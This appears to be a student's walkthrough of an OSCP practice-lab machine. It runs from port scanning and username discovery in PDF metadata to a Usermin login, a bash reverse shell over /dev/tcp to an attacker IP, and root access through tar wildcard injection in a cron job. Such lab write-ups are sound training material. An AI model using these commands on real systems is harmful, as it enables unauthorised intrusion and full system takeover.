## Initial Foothold

Port scan `192.168.139.157`
```
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 114      120          4096 Nov 02  2022 backup
22/tcp    open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 fd:96:07:a7:84:dd:06:5d:a3:fe:88:5c:11:de:fe:88 (ECDSA)
|_  256 0c:cc:ae:f5:a3:47:63:dc:34:18:17:12:d4:36:ba:b3 (ED25519)
80/tcp    open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-title: Apache2 Ubuntu Default Page: It works
20000/tcp open  dnp?
| ssl-cert: Subject: commonName=*/organizationName=Usermin Webserver on oscp
| Issuer: commonName=*/organizationName=Usermin Webserver on oscp
| fingerprint-strings: 
|   JavaRMI, oracle-tns: 
|     HTTP/1.0 200 Document follows
|     Server: MiniServ/1.820
|     Date: Fri, 11 Dec 2026 14:02:25 GMT
|     Content-type: text/html; Charset=utf-8
|     Connection: close
|     style='color: #de0000; margin-bottom: -8px;'>Error - Document follows</h2>
|_    <p>This web server is running in SSL mode. Try the URL <a href='https://lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:20000/'>https://lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:20000/</a> instead.</p>
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port20000-TCP:V=7.991%I=7%D=12/11%Time=6B1C0272%P=x86_64-pc-linux-gnu%r
SF:(JavaRMI,1C0,"HTTP/1\.0\x20200\x20Document\x20follows\r\nServer:\x20Min
SF:iServ/1\.820\r\nDate:\x20Fri,\x2011\x20Dec\x202026\x2014:02:25\x20GMT\r
SF:\nContent-type:\x20text/html;\x20Charset=utf-8\r\nConnection:\x20close\
SF:r\n\r\n<h2\x20style='color:\x20#de0000;\x20margin-bottom:\x20-8px;'>Err
SF:or\x20-\x20Document\x20follows</h2>\n<p>This\x20web\x20server\x20is\x20
SF:running\x20in\x20SSL\x20mode\.\x20Try\x20the\x20URL\x20<a\x20href='http
SF:s://lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:20000/'>https:/
SF:/lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:20000/</a>\x20inst
SF:ead\.</p>\n")%r(oracle-tns,1C0,"HTTP/1\.0\x20200\x20Document\x20follows
SF:\r\nServer:\x20MiniServ/1\.820\r\nDate:\x20Fri,\x2011\x20Dec\x202026\x2
SF:014:02:25\x20GMT\r\nContent-type:\x20text/html;\x20Charset=utf-8\r\nCon
SF:nection:\x20close\r\n\r\n<h2\x20style='color:\x20#de0000;\x20margin-bot
SF:tom:\x20-8px;'>Error\x20-\x20Document\x20follows</h2>\n<p>This\x20web\x
SF:20server\x20is\x20running\x20in\x20SSL\x20mode\.\x20Try\x20the\x20URL\x
SF:20<a\x20href='https://lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-0
SF:89:20000/'>https://lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:
SF:20000/</a>\x20instead\.</p>\n");
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 21 - login ftp anonymously and got all the pdf but they are templates with little to no information
- 80 - ubuntu default page with nothing on feroxbuster
- 2000 - usermin. Search for usermin exploit and tried all three but all three failed.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/charlie]
└─$ php 1997.php 192.168.139.157 20000 https /home      
Attacking 192.168.139.157
---------------------------------
---------------------------------
Coded by joffer , http://securitydot.net

# milw0rm.com [2006-07-09]                 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/charlie]
└─$ perl 22275.pl 192.168.139.157                                                                                 
Webmin 1.050 - 1.060 Remote SID Injection Exploit
By Carl Livitt <carl at learningshophull dot co dot uk>

sh: 1: Syntax error: Bad fd number
You should now have a session_id of 1234567890 for user 'admin' on host 192.168.139.157.
Just set two cookies in your browser:
        testing=1
        sid=1234567890
and you will be authenticated to the webmin server!

Note: This will only work on a webmin server configured with the 'passdelay' option.

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/charlie]
└─$ python3 52254.py -u https://192.168.139.157:20000 -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt 
  File "/home/kali/offsec/challengelab/OSCPC/charlie/52254.py", line 49
    if "Failed to change password: The current password is incorrect." in response.text:
IndentationError: unexpected indent
```

Exiftool the pdfs we found in port 21 as there is nothing left and we get three users: cassie, mark and robert.
```
┌──(kali㉿kali)-[~/…/challengelab/OSCPC/charlie/backup]
└─$ exiftool BROCHURE-TEMPLATE.pdf 
ExifTool Version Number         : 13.55
File Name                       : BROCHURE-TEMPLATE.pdf
Directory                       : .
File Size                       : 146 kB
File Modification Date/Time     : 2022:11:02 05:07:40-04:00
File Access Date/Time           : 2026:12:11 09:05:39-05:00
File Inode Change Date/Time     : 2026:12:11 09:05:36-05:00
File Permissions                : -rw-rw-r--
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.5
Linearized                      : No
Page Count                      : 2
Language                        : en-US
Tagged PDF                      : Yes
Producer                        : Microsoft® Word 2016
Creator                         : Microsoft® Word 2016
Create Date                     : 2022:11:02 11:07:40+02:00
Modify Date                     : 2022:11:02 11:07:40+02:00

┌──(kali㉿kali)-[~/…/challengelab/OSCPC/charlie/backup]
└─$ exiftool CALENDAR-TEMPLATE.pdf 
ExifTool Version Number         : 13.55
File Name                       : CALENDAR-TEMPLATE.pdf
Directory                       : .
File Size                       : 160 kB
File Modification Date/Time     : 2022:11:02 05:34:14-04:00
File Access Date/Time           : 2026:12:11 09:05:54-05:00
File Inode Change Date/Time     : 2026:12:11 09:05:36-05:00
File Permissions                : -rw-rw-r--
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.5
Linearized                      : No
Page Count                      : 1
Language                        : en-US
Tagged PDF                      : Yes
Producer                        : Microsoft® Word 2016
Creator                         : Microsoft® Word 2016
Create Date                     : 2022:11:02 11:34:14+02:00
Modify Date                     : 2022:11:02 11:34:14+02:00

┌──(kali㉿kali)-[~/…/challengelab/OSCPC/charlie/backup]
└─$ exiftool FUNCTION-TEMPLATE.pdf 
ExifTool Version Number         : 13.55
File Name                       : FUNCTION-TEMPLATE.pdf
Directory                       : .
File Size                       : 337 kB
File Modification Date/Time     : 2022:11:02 05:38:03-04:00
File Access Date/Time           : 2026:12:11 09:06:00-05:00
File Inode Change Date/Time     : 2026:12:11 09:05:37-05:00
File Permissions                : -rw-rw-r--
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.5
Linearized                      : No
Page Count                      : 1
Language                        : en-US
Tagged PDF                      : Yes
Author                          : Cassie
Creator                         : Microsoft® Word 2016
Create Date                     : 2022:11:02 11:38:02+02:00
Modify Date                     : 2022:11:02 11:38:02+02:00
Producer                        : Microsoft® Word 2016

┌──(kali㉿kali)-[~/…/challengelab/OSCPC/charlie/backup]
└─$ exiftool NEWSLETTER-TEMPLATE.pdf 
ExifTool Version Number         : 13.55
File Name                       : NEWSLETTER-TEMPLATE.pdf
Directory                       : .
File Size                       : 739 kB
File Modification Date/Time     : 2022:11:02 05:11:56-04:00
File Access Date/Time           : 2026:12:11 09:06:06-05:00
File Inode Change Date/Time     : 2026:12:11 09:05:36-05:00
File Permissions                : -rw-rw-r--
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.5
Linearized                      : No
Page Count                      : 2
Language                        : en-US
Tagged PDF                      : Yes
Author                          : Mark
Creator                         : Microsoft® Word 2016
Create Date                     : 2022:11:02 11:11:56+02:00
Modify Date                     : 2022:11:02 11:11:56+02:00
Producer                        : Microsoft® Word 2016

┌──(kali㉿kali)-[~/…/challengelab/OSCPC/charlie/backup]
└─$ exiftool REPORT-TEMPLATE.pdf    
ExifTool Version Number         : 13.55
File Name                       : REPORT-TEMPLATE.pdf
Directory                       : .
File Size                       : 889 kB
File Modification Date/Time     : 2022:11:02 05:08:27-04:00
File Access Date/Time           : 2026:12:11 09:06:17-05:00
File Inode Change Date/Time     : 2026:12:11 09:05:36-05:00
File Permissions                : -rw-rw-r--
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.5
Linearized                      : No
Page Count                      : 2
Language                        : en-US
Tagged PDF                      : Yes
Author                          : Robert
Creator                         : Microsoft® Word 2016
Create Date                     : 2022:11:02 11:08:26+02:00
Modify Date                     : 2022:11:02 11:08:26+02:00
Producer                        : Microsoft® Word 2016 
```

We managed to login to port 20000 with `cassie:cassie` credentials.
Under the command shell, we do a reverse shell back to our kali terminal penelope port 20000.
```
/bin/sh -i >& /dev/tcp/192.168.45.167/20000 0>&1
```



## Privesc
- `sudo -l` - nothing
- Check SUID - nothing
- Check capabilities - nothing

run linpeas.sh nothing.

Check cronjobs.
```
cassie@lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:~$ cd /etc/cron.d
cassie@lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:/etc/cron.d$ ls
2minutes  e2scrub_all
cassie@lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:/etc/cron.d$ cat 2minutes 
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
*/2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz *
cassie@lab-pwk2-student-cl6-157-ubuntu2204-charlie-247-089:/etc/cron.d$ 
```

So every 2 minutes, root runs `tar` inside `/opt/admin`. So if the folder contains a file literally named `--checkpoint-action=exec=sh evil.sh`, tar receives it as a _command-line option_, not a filename — tar can't tell the difference.
```
cd /opt/admin

nano evil.sh
#!/bin/bash
chmod u+s /bin/bash
chmod +x evil.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh evil.sh'

ls -lah /bin/bash
-rwsr-xr-x 1 root root 1.4M Jan  6  2022 /bin/bash
bash -p
bash-5.1# whoami
root
```